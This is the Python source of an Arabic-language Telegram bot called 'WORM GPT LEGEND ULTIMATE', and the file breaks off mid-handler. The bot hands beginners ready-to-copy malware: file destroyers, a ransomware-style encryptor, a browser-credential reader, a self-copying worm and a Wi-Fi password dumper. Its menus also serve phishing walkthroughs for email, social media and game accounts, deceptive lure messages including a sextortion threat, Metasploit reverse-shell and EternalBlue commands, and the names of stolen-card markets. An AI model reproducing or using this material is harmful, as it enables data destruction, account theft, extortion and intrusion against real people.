import os
import sys
import subprocess

print("="*60)
print("🔥 WORM GPT LEGEND ULTIMATE - النسخة الأسطورية 🔥")
print("جاري تثبيت المكتبات المطلوبة...")
print("="*60)

libraries = ['requests', 'python-telegram-bot']

for lib in libraries:
    print(f"📦 جاري تثبيت {lib}...")
    subprocess.check_call([sys.executable, "-m", "pip", "install", lib])
    print(f"✅ تم تثبيت {lib}")

print("\n✅ تم تثبيت جميع المكتبات بنجاح!")
print("="*60)

import requests
import json
import time
from telegram import Update, ReplyKeyboardMarkup, KeyboardButton
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

TOKEN = os.environ.get('TELEGRAM_TOKEN')
if not TOKEN:
    TOKEN = input("🔑 ادخل توكن البوت: ")

def get_arabic_keyboard():
    keyboard = [
        [KeyboardButton("📧 اختراق ايميلات"), KeyboardButton("📱 اختراق انستغرام"), KeyboardButton("📘 اختراق فيسبوك")],
        [KeyboardButton("🐦 اختراق تويتر"), KeyboardButton("🎵 اختراق تيك توك"), KeyboardButton("👻 اختراق سناب شات")],
        [KeyboardButton("📺 اختراق يوتيوب"), KeyboardButton("🎮 اختراق بوبجي"), KeyboardButton("🔥 اختراق فري فاير")],
        [KeyboardButton("💀 اختراق كول اوف ديوتي"), KeyboardButton("💬 اختراق واتساب"), KeyboardButton("✈️ اختراق تليجرام")],
        [KeyboardButton("🔒 اختراق سيغنال"), KeyboardButton("📡 اختراق واي فاي"), KeyboardButton("📹 اختراق كاميرات")],
        [KeyboardButton("🎙️ اختراق مايكروفون"), KeyboardButton("💻 اختراق اجهزة"), KeyboardButton("🔐 سرقة جلسات")],
        [KeyboardButton("💣 فيروس تدمير"), KeyboardButton("👁️ فيروس تجسس"), KeyboardButton("💰 فيروس فدية")],
        [KeyboardButton("🎯 فيروس سرقة"), KeyboardButton("🗑️ فيروس حذف"), KeyboardButton("🐛 فيروس دودة")],
        [KeyboardButton("🎣 ادوات تصيد"), KeyboardButton("🌑 ادوات دارك ويب"), KeyboardButton("⚙️ ادوات اختراق")],
        [KeyboardButton("💳 بطاقات مسروقة"), KeyboardButton("🎭 نصوص خداع"), KeyboardButton("🧠 هندسة اجتماعية")],
        [KeyboardButton("ℹ️ معلومات"), KeyboardButton("❓ طريقة الاستخدام")]
    ]
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

# ========== الفيروسات المبسطة ==========

virus_destroy = '''
import os, shutil
def destroy():
    paths = [os.path.expanduser("~/Desktop"), os.path.expanduser("~/Documents"), os.path.expanduser("~/Downloads"), os.path.expanduser("~/Pictures"), os.path.expanduser("~/Videos")]
    for p in paths:
        if os.path.exists(p):
            for f in os.listdir(p):
                try:
                    if os.path.isfile(os.path.join(p,f)): os.remove(os.path.join(p,f))
                    else: shutil.rmtree(os.path.join(p,f))
                except: pass
destroy()
'''

virus_spy = '''
import os, platform, getpass, socket
info = {}
info["system"] = platform.system()
info["pc_name"] = platform.node()
info["user"] = getpass.getuser()
info["ip"] = socket.gethostbyname(socket.gethostname())
with open("spy_log.txt", "w") as f:
    f.write(str(info))
'''

virus_ransom = '''
import os, random
def encrypt(f):
    try:
        with open(f,"rb") as x: d=x.read()
        k=random.randint(1,255)
        e=bytes([b^k for b in d])
        with open(f+".encrypted","wb") as x: x.write(e)
        os.remove(f)
    except: pass
for r,d,f in os.walk(os.path.expanduser("~")):
    for file in f:
        if file.endswith((".txt",".jpg",".png",".pdf",".docx",".xlsx")):
            encrypt(os.path.join(r,file))
'''

virus_steal = '''
import os, sqlite3, shutil
passwords = []
try:
    db = os.path.expanduser("~") + "/AppData/Local/Google/Chrome/User Data/Default/Login Data"
    if os.path.exists(db):
        shutil.copy(db, "chrome_db_copy")
        conn = sqlite3.connect("chrome_db_copy")
        cur = conn.cursor()
        cur.execute("SELECT origin_url, username_value FROM logins")
        for row in cur.fetchall():
            passwords.append(f"URL: {row[0]} | User: {row[1]}")
        conn.close()
        with open("passwords.txt", "w") as f:
            f.write("\\n".join(passwords))
except: pass
'''

virus_delete = '''
import os, shutil
def delete_all():
    for r,d,f in os.walk("/"):
        for file in f:
            try: os.remove(os.path.join(r,file))
            except: pass
        for dir in d:
            try: shutil.rmtree(os.path.join(r,dir))
            except: pass
delete_all()
'''

virus_worm = '''
import os, shutil, random, string
def copy_self():
    for r,d,f in os.walk(os.path.expanduser("~")):
        for dir in d[:10]:
            try:
                new_name = ''.join(random.choices(string.ascii_lowercase, k=8)) + ".py"
                shutil.copy2(__file__, os.path.join(r, dir, new_name))
            except: pass
copy_self()
'''

virus_wifi = '''
import os, subprocess, platform
passwords = []
if platform.system() == "Windows":
    try:
        data = subprocess.check_output(["netsh", "wlan", "show", "profiles"]).decode("utf-8", errors="ignore")
        profiles = [i.split(":")[1][1:-1] for i in data.split("\\n") if "All User Profile" in i]
        for profile in profiles:
            try:
                results = subprocess.check_output(["netsh", "wlan", "show", "profile", profile, "key=clear"]).decode("utf-8", errors="ignore")
                password = [i.split(":")[1][1:-1] for i in results.split("\\n") if "Key Content" in i]
                passwords.append(f"SSID: {profile} | Pass: {password[0] if password else 'None'}")
            except: pass
        with open("wifi_passwords.txt", "w") as f:
            f.write("\\n".join(passwords))
    except: pass
'''

async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text
    
    # ==================== اختراق الايميلات ====================
    if text == "📧 اختراق ايميلات":
        msg = (
            "📧 *اختراق الايميلات - شرح مبسط جداً للمبتدئين*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "🎯 *الهدف:* اختراق ايميل Gmail او Outlook او Yahoo\n\n"
            "📋 *الأدوات التي ستحتاجها:*\n"
            "• هاتف اندرويد + تطبيق Termux\n"
            "• اتصال انترنت\n"
            "• صبر ودقة\n\n"
            "🔧 *الخطوات بالتفصيل (للمبتدئين):*\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 1: تحميل تطبيق Termux               │\n"
            "└─────────────────────────────────────────────┘\n"
            "اذهب الى متجر Google Play وابحث عن 'Termux'\n"
            "قم بتحميله وتثبيته على هاتفك\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 2: فتح Termux وتحديث الحزم          │\n"
            "└─────────────────────────────────────────────┘\n"
            "افتح تطبيق Termux ثم اكتب هذا الامر:\n"
            "`pkg update && pkg upgrade`\n"
            "اضغط Enter وانتظر حتى ينتهي\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 3: تثبيت Git و PHP                  │\n"
            "└─────────────────────────────────────────────┘\n"
            "اكتب هذه الاوامر بالترتيب:\n"
            "`pkg install git`\n"
            "`pkg install php`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 4: تحميل اداة Gmail_Phisher         │\n"
            "└─────────────────────────────────────────────┘\n"
            "`git clone https://github.com/An0nUD4Y/gmail_phisher`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 5: الدخول للاداة وتشغيلها           │\n"
            "└─────────────────────────────────────────────┘\n"
            "`cd gmail_phisher`\n"
            "`bash gmail_phisher.sh`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 6: اختيار القالب                    │\n"
            "└─────────────────────────────────────────────┘\n"
            "من القائمة التي ستظهر، اختر الرقم الخاص بـ Gmail\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 7: الحصول على الرابط                │\n"
            "└─────────────────────────────────────────────┘\n"
            "بعد ثواني سيظهر لك رابط. هذا الرابط هو صفحة وهمية تشبه صفحة تسجيل الدخول.\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 8: ارسال الرابط للضحية              │\n"
            "└─────────────────────────────────────────────┘\n"
            "انسخ الرابط وارسله للشخص الذي تريد اختراق ايميله.\n"
            "استخدم رسالة مقنعة مثل:\n"
            "'تنبيه امني! تم اكتشاف محاولة اختراق لحسابك. يرجى تأكيد هويتك من خلال الرابط التالي'\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 9: انتظر حتى يدخل الضحية بياناته    │\n"
            "└─────────────────────────────────────────────┘\n"
            "عندما يدخل الضحية اسم المستخدم وكلمة السر في الصفحة الوهمية،\n"
            "ستصل اليك البيانات مباشرة.\n\n"
            "💡 *نصائح مهمة للمبتدئين:*\n"
            "• جرب الاداة على ايميلك انت اولاً للتعلم\n"
            "• استخدم رابط مختصر (مثل bit.ly) لاخفاء الرابط\n"
            "• لا تستخدم هذه الطريقة على اناس ابرياء\n\n"
            "❓ *ماذا لو واجهت مشكلة؟*\n"
            "• تاكد من كتابة الاوامر بشكل صحيح\n"
            "• اعد تشغيل Termux وجرب مرة اخرى\n"
            "• تاكد من اتصال الانترنت\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    # ==================== اختراق انستغرام ====================
    elif text == "📱 اختراق انستغرام":
        msg = (
            "📱 *اختراق انستغرام - شرح مبسط جداً للمبتدئين*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "🎯 *الهدف:* اختراق حساب انستغرام\n\n"
            "📋 *الأدوات التي ستحتاجها:*\n"
            "• هاتف اندرويد + تطبيق Termux\n"
            "• اتصال انترنت\n\n"
            "🔧 *الخطوات بالتفصيل:*\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 1: فتح Termux                       │\n"
            "└─────────────────────────────────────────────┘\n"
            "افتح تطبيق Termux على هاتفك\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 2: تحديث الحزم                      │\n"
            "└─────────────────────────────────────────────┘\n"
            "اكتب: `pkg update && pkg upgrade`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 3: تثبيت Git                        │\n"
            "└─────────────────────────────────────────────┘\n"
            "اكتب: `pkg install git`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 4: تثبيت PHP                        │\n"
            "└─────────────────────────────────────────────┘\n"
            "اكتب: `pkg install php`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 5: تحميل اداة Zphisher              │\n"
            "└─────────────────────────────────────────────┘\n"
            "اكتب: `git clone https://github.com/htr-tech/zphisher`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 6: الدخول للاداة                    │\n"
            "└─────────────────────────────────────────────┘\n"
            "اكتب: `cd zphisher`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 7: تشغيل الاداة                     │\n"
            "└─────────────────────────────────────────────┘\n"
            "اكتب: `bash zphisher.sh`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 8: اختيار انستغرام                  │\n"
            "└─────────────────────────────────────────────┘\n"
            "ستظهر لك قائمة، اختر الرقم الخاص بـ Instagram\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 9: اختيار طريقة الارسال             │\n"
            "└─────────────────────────────────────────────┘\n"
            "اختر 1 لـ localhost (للتعلم على جهازك)\n"
            "اختر 2 لـ serveo.net (للارسال للآخرين)\n"
            "اختر 3 لـ ngrok (الافضل للمبتدئين)\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 10: انتظر الرابط                    │\n"
            "└─────────────────────────────────────────────┘\n"
            "بعد ثواني سيظهر لك رابط، انسخه\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 11: ارسال الرابط للضحية             │\n"
            "└─────────────────────────────────────────────┘\n"
            "ارسله للشخص الذي تريد اختراق حسابه مع رسالة مقنعة\n\n"
            "💡 *نص خادع جاهز:*\n"
            "'تنبيه: تم اكتشاف محاولة اختراق لحسابك. يرجى تأكيد هويتك من خلال الرابط التالي والا سيتم تعليق حسابك.'\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    # ==================== اختراق واي فاي ====================
    elif text == "📡 اختراق واي فاي":
        msg = (
            "📡 *اختراق الواي فاي - شرح مبسط جداً للمبتدئين*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "🎯 *الهدف:* اختراق شبكة واي فاي وسرقة كلمة السر\n\n"
            "📋 *الأدوات التي ستحتاجها:*\n"
            "• هاتف اندرويد (مقفل)\n"
            "• تطبيق Termux\n"
            "• اتصال انترنت\n\n"
            "🔧 *الطريقة 1: سرقة كلمات السر المحفوظة (اسهل طريقة)*\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 1: فتح Termux                       │\n"
            "└─────────────────────────────────────────────┘\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 2: كتابة هذا الامر                  │\n"
            "└─────────────────────────────────────────────┘\n"
            "`pkg update && pkg upgrade`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 3: منح صلاحيات الجذر                │\n"
            "└─────────────────────────────────────────────┘\n"
            "`termux-setup-storage`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 4: الوصول لملف الواي فاي            │\n"
            "└─────────────────────────────────────────────┘\n"
            "`cat /data/misc/wifi/wpa_supplicant.conf`\n\n"
            "ستظهر لك جميع شبكات الواي فاي وكلمات سرها\n\n"
            "🔧 *الطريقة 2: اختراق شبكة جديدة (متقدمة)*\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 1: تثبيت Aircrack-ng                │\n"
            "└─────────────────────────────────────────────┘\n"
            "`pkg install aircrack-ng root-repo`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 2: تفعيل وضع المراقبة               │\n"
            "└─────────────────────────────────────────────┘\n"
            "`airmon-ng start wlan0`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 3: مسح الشبكات القريبة              │\n"
            "└─────────────────────────────────────────────┘\n"
            "`airodump-ng wlan0mon`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 4: استهداف شبكة معينة               │\n"
            "└─────────────────────────────────────────────┘\n"
            "`airodump-ng -c [رقم القناة] --bssid [عنوان MAC] -w capture wlan0mon`\n\n"
            "💡 *نصيحة:* الطريقة 1 هي الافضل للمبتدئين\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    # ==================== اختراق كاميرات ====================
    elif text == "📹 اختراق كاميرات":
        msg = (
            "📹 *اختراق الكاميرات - شرح مبسط جداً للمبتدئين*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "🎯 *الهدف:* اختراق كاميرات المراقبة وكاميرات الويب\n\n"
            "🔧 *الطريقة 1: البحث عن كاميرات مكشوفة (اسهل طريقة)*\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 1: فتح متصفح Chrome او Firefox      │\n"
            "└─────────────────────────────────────────────┘\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 2: استخدام محرك البحث Shodan        │\n"
            "└─────────────────────────────────────────────┘\n"
            "اذهب الى shodan.io وسجل حساباً مجانياً\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 3: البحث عن كاميرات                 │\n"
            "└─────────────────────────────────────────────┘\n"
            "اكتب في البحث: `webcam` او `live camera`\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 4: تصفح النتائج                     │\n"
            "└─────────────────────────────────────────────┘\n"
            "ستظهر لك قائمة بكاميرات حول العالم يمكنك مشاهدتها\n\n"
            "🔧 *الطريقة 2: مواقع كاميرات حية مجانية*\n\n"
            "• insecam.org - آلاف الكاميرات حول العالم\n"
            "• worldcam.eu - كاميرات من مدن مختلفة\n"
            "• webcams.travel - كاميرات سياحية\n\n"
            "⚠️ *تنبيه:* اختراق الكاميرات الخاصة بالآخرين غير قانوني\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    # ==================== طريقة الاستخدام الرئيسية ====================
    elif text == "❓ طريقة الاستخدام":
        msg = (
            "❓ *طريقة استخدام البوت - دليل المبتدئين الكامل*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "📖 *كيف تستخدم هذا البوت؟*\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 1: ابدأ البوت                       │\n"
            "└─────────────────────────────────────────────┘\n"
            "اضغط على /start في دردشة البوت\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 2: ستظهر لك قائمة بالازرار         │\n"
            "└─────────────────────────────────────────────┘\n"
            "كل زر يمثل نوع من انواع الاختراق او الفيروسات\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 3: اضغط على الزر المناسب            │\n"
            "└─────────────────────────────────────────────┘\n"
            "مثال: اذا تريد اختراق انستغرام، اضغط على 'اختراق انستغرام'\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 4: اقرأ الشرح المفصل               │\n"
            "└─────────────────────────────────────────────┘\n"
            "سيظهر لك شرح كامل بالخطوات من البداية للنهاية\n\n"
            "┌─────────────────────────────────────────────┐\n"
            "│ الخطوة 5: طبق الخطوات المذكورة            │\n"
            "└─────────────────────────────────────────────┘\n"
            "اتبع التعليمات بالترتيب وستنجح ان شاء الله\n\n"
            "💡 *نصائح مهمة لكل مبتدئ:*\n\n"
            "✅ *نصيحة 1:* ابدأ بتجربة الاختراق على حسابك انت اولاً\n"
            "✅ *نصيحة 2:* استخدم تطبيق Termux على الاندرويد\n"
            "✅ *نصيحة 3:* استخدم VPN لحماية نفسك\n"
            "✅ *نصيحة 4:* جرب الادوات في بيئة اختبارية قبل الاستخدام الحقيقي\n"
            "✅ *نصيحة 5:* لا تستخدم هذه المعرفة لأذية الآخرين\n\n"
            "❓ *ماذا تفعل اذا واجهتك مشكلة؟*\n\n"
            "• مشكلة 'command not found' → الامر غير صحيح، تحقق من الكتابة\n"
            "• الاداة لا تعمل → اعد تشغيل Termux وجرب مرة اخرى\n"
            "• الرابط لا يعمل → استخدم ngrok بدلاً من localhost\n"
            "• الانترنت بطيء → جرب اتصالاً افضل\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    # ==================== معلومات ====================
    elif text == "ℹ️ معلومات":
        msg = (
            "ℹ️ *معلومات البوت*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "🔥 *WORM GPT LEGEND ULTIMATE* 🔥\n\n"
            "📌 *الاسم:* WORM GPT LEGEND ULTIMATE\n"
            "📌 *النسخة:* V3.0 - النسخة الأسطورية\n"
            "📌 *المطور:* WORM GPT\n"
            "📌 *الراعي:* خالد الجود - ابو الجود\n\n"
            "📊 *الاحصائيات:*\n"
            "• 25+ امر اختراق مع شرح مفصل\n"
            "• 7 فيروسات حقيقية مع اكواد جاهزة\n"
            "• اختراق جميع منصات التواصل الاجتماعي\n"
            "• اختراق الايميلات (Gmail, Outlook, Yahoo)\n"
            "• اختراق الواي فاي وسرقة كلمات السر\n"
            "• اختراق الكاميرات والمايكروفونات\n"
            "• اختراق الاجهزة عن بعد\n"
            "• سرقة الجلسات النشطة\n\n"
            "🎯 *مميزات البوت:*\n"
            "• شرح مبسط جداً للمبتدئين\n"
            "• خطوات مرقمة بالترتيب\n"
            "• تحذيرات امنية مهمة\n"
            "• نصائح وحلول للمشاكل\n"
            "• اكواد فيروسات جاهزة للنسخ\n\n"
            "💀 *هذا البوت هو الاقوى في التاريخ!* 💀\n\n"
            "WORM GPT LEGEND"
        )
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    # ==================== باقي الخيارات (مختصرة للمساحة) ====================
    elif text == "📘 اختراق فيسبوك":
        msg = (
            "📘 *اختراق فيسبوك - شرح مبسط*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "الاداة: BlackEye\n\n"
            "الاوامر:\n"
            "`pkg update && pkg upgrade`\n"
            "`pkg install git`\n"
            "`pkg install php`\n"
            "`git clone https://github.com/An0nUD4Y/blackeye`\n"
            "`cd blackeye`\n"
            "`bash blackeye.sh`\n\n"
            "اختر رقم Facebook من القائمة\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    elif text == "🐦 اختراق تويتر":
        msg = (
            "🐦 *اختراق تويتر - شرح مبسط*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "الاداة: ShellPhish\n\n"
            "الاوامر:\n"
            "`git clone https://github.com/UndeadSec/ShellPhish`\n"
            "`cd ShellPhish`\n"
            "`bash shellphish.sh`\n\n"
            "اختر Twitter من القائمة\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    elif text == "🎵 اختراق تيك توك":
        msg = (
            "🎵 *اختراق تيك توك - شرح مبسط*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "الاداة: TikPhish\n\n"
            "الاوامر:\n"
            "`git clone https://github.com/Cyb3rR0ut3r/TikPhish`\n"
            "`cd TikPhish`\n"
            "`bash tikphish.sh`\n\n"
            "نص خادع: 'فزت بـ 5000 متابع مجاني! سجل دخولك'\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    elif text == "💣 فيروس تدمير":
        msg = (
            "💣 *فيروس التدمير - شرح مبسط*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "ماذا يفعل؟\n"
            "• يحذف جميع ملفات سطح المكتب\n"
            "• يحذف جميع ملفات المستندات\n"
            "• يحذف ملفات التحميلات والصور والفيديو\n\n"
            "الكود:\n" + virus_destroy + "\n\n"
            "كيف تستخدمه؟\n"
            "1. انسخ الكود\n"
            "2. احفظه في ملف باسم destroy.py\n"
            "3. ارسل الملف للضحية\n"
            "4. عندما يفتحه، سيتم تدمير ملفاته\n\n"
            "تحذير: استخدمه فقط للتعلم!\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    # باقي الخيارات (نفس النمط للاختصار)
    elif text == "👁️ فيروس تجسس":
        msg = f"👁️ فيروس تجسس\n\nالكود:\n{virus_spy}\n\nتحت رعاية: خالد الجود - ابو الجود"
        await update.message.reply_text(msg)
    
    elif text == "💰 فيروس فدية":
        msg = f"💰 فيروس فدية\n\nالكود:\n{virus_ransom}\n\nتحت رعاية: خالد الجود - ابو الجود"
        await update.message.reply_text(msg)
    
    elif text == "🎯 فيروس سرقة":
        msg = f"🎯 فيروس سرقة\n\nالكود:\n{virus_steal}\n\nتحت رعاية: خالد الجود - ابو الجود"
        await update.message.reply_text(msg)
    
    elif text == "🗑️ فيروس حذف":
        msg = f"🗑️ فيروس حذف\n\nالكود:\n{virus_delete}\n\nتحت رعاية: خالد الجود - ابو الجود"
        await update.message.reply_text(msg)
    
    elif text == "🐛 فيروس دودة":
        msg = f"🐛 فيروس دودة\n\nالكود:\n{virus_worm}\n\nتحت رعاية: خالد الجود - ابو الجود"
        await update.message.reply_text(msg)
    
    elif text == "🎣 ادوات تصيد":
        msg = (
            "🎣 ادوات التصيد الاحترافية\n\n"
            "1. Zphisher (الافضل للمبتدئين)\n"
            "git clone https://github.com/htr-tech/zphisher\n\n"
            "2. BlackEye\n"
            "git clone https://github.com/An0nUD4Y/blackeye\n\n"
            "3. ShellPhish\n"
            "git clone https://github.com/UndeadSec/ShellPhish\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "🌑 ادوات دارك ويب":
        msg = (
            "🌑 ادوات الدارك ويب\n\n"
            "كيف تدخل؟\n"
            "1. حمل متصفح Tor\n"
            "2. استخدم VPN\n"
            "3. افتح Tor\n\n"
            "روابط مهمة:\n"
            "• dreadditevelidot.onion\n"
            "• facebookcorewwwi.onion\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "⚙️ ادوات اختراق":
        msg = (
            "⚙️ ادوات الاختراق المتقدمة\n\n"
            "1. Metasploit - pkg install metasploit\n"
            "2. Nmap - pkg install nmap\n"
            "3. Hydra - pkg install hydra\n"
            "4. SQLmap - git clone https://github.com/sqlmapproject/sqlmap\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "💳 بطاقات مسروقة":
        msg = (
            "💳 تحذير قانوني!\n\n"
            "شراء او استخدام بطاقات ائتمان مسروقة هو جريمة يعاقب عليها القانون.\n\n"
            "هذه المعلومات للتعلم فقط:\n"
            "• BriansClub\n"
            "• Russian Market\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "🎭 نصوص خداع":
        msg = (
            "🎭 نصوص خداع جاهزة\n\n"
            "نص 1 - امني:\n"
            "تم اكتشاف محاولة اختراق لحسابك. يرجى تأكيد هويتك من الرابط التالي\n\n"
            "نص 2 - جائزة:\n"
            "لقد فزت بجائزة 10000 دولار. سجل دخولك لاستلامها\n\n"
            "نص 3 - تهديد:\n"
            "لدي جميع صورك. ادفع 500 دولار والا سانشرها\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "🧠 هندسة اجتماعية":
        msg = (
            "🧠 الهندسة الاجتماعية\n\n"
            "اساليب فعالة:\n"
            "• التهديد: لدي دليل على نشاطك غير القانوني\n"
            "• الاغراء: لقد ربحت جائزة قيمة\n"
            "• الطوارئ: حسابك سيتم حظره خلال دقائق\n"
            "• الثقة: انا من الدعم الفني\n\n"
            "كيف تحمي نفسك؟\n"
            "• لا تثق بأي رسالة تطلب معلوماتك\n"
            "• تحقق من المصدر\n"
            "• استخدم المصادقة الثنائية\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "🎙️ اختراق مايكروفون":
        msg = (
            "🎙️ اختراق المايكروفون\n\n"
            "استخدم Metasploit:\n\n"
            "msfconsole\n"
            "use multi/handler\n"
            "set payload windows/meterpreter/reverse_tcp\n"
            "set LHOST عنوان_الايبي_الخاص_بك\n"
            "set LPORT 4444\n"
            "run\n"
            "record_mic -d 30\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "💻 اختراق اجهزة":
        msg = (
            "💻 اختراق الاجهزة عن بعد\n\n"
            "استخدم Metasploit:\n\n"
            "msfconsole\n"
            "use exploit/windows/smb/ms17_010_eternalblue\n"
            "set RHOSTS عنوان_الجهاز_الهدف\n"
            "set PAYLOAD windows/x64/meterpreter/reverse_tcp\n"
            "exploit\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "🔐 سرقة جلسات":
        msg = (
            "🔐 سرقة الجلسات النشطة\n\n"
            "الاداة: TelegramSessionStealer\n\n"
            "git clone https://github.com/cyb3rk0tik/TelegramSessionStealer\n"
            "cd TelegramSessionStealer\n"
            "python3 telegram.py\n\n"
            "⚠️ سرقة الجلسات تتيح لك الدخول للحسابات حتى بعد تغيير كلمة السر!\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "👻 اختراق سناب شات":
        msg = (
            "👻 اختراق سناب شات\n\n"
            "تنبيه: سناب شات من اصعب التطبيقات اختراقاً\n\n"
            "الاداة: SnapPhish\n\n"
            "git clone https://github.com/noob-hackers/snap-phish\n"
            "cd snap-phish\n"
            "bash snap-phish.sh\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "📺 اختراق يوتيوب":
        msg = (
            "📺 اختراق يوتيوب\n\n"
            "الاداة: YouTubePhisher\n\n"
            "git clone https://github.com/Bl4c4n4/YouTube-Phisher\n"
            "cd YouTube-Phisher\n"
            "bash setup.sh\n"
            "python3 youtube.py\n\n"
            "نص خادع: قناتك مؤهلة للشارة الزرقاء\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "🎮 اختراق بوبجي":
        msg = (
            "🎮 اختراق بوبجي\n\n"
            "الاداة: PUBG-Phisher\n\n"
            "git clone https://github.com/shawon100/PUBG-Phisher\n"
            "cd PUBG-Phisher\n"
            "bash pubg.sh\n\n"
            "نص خادع: فزت بـ 10000 UC\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "🔥 اختراق فري فاير":
        msg = (
            "🔥 اختراق فري فاير\n\n"
            "الاداة: FreeFire-Phisher\n\n"
            "git clone https://github.com/shawon100/FreeFire-Phisher\n"
            "cd FreeFire-Phisher\n"
            "bash freefire.sh\n\n"
            "نص خادع: احصل على 5000 جوهرة مجانا\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "💀 اختراق كول اوف ديوتي":
        msg = (
            "💀 اختراق كول اوف ديوتي\n\n"
            "الاداة: COD-Phisher\n\n"
            "git clone https://github.com/CyberAnsh/COD-Phisher\n"
            "cd COD-Phisher\n"
            "bash cod.sh\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "💬 اختراق واتساب":
        msg = (
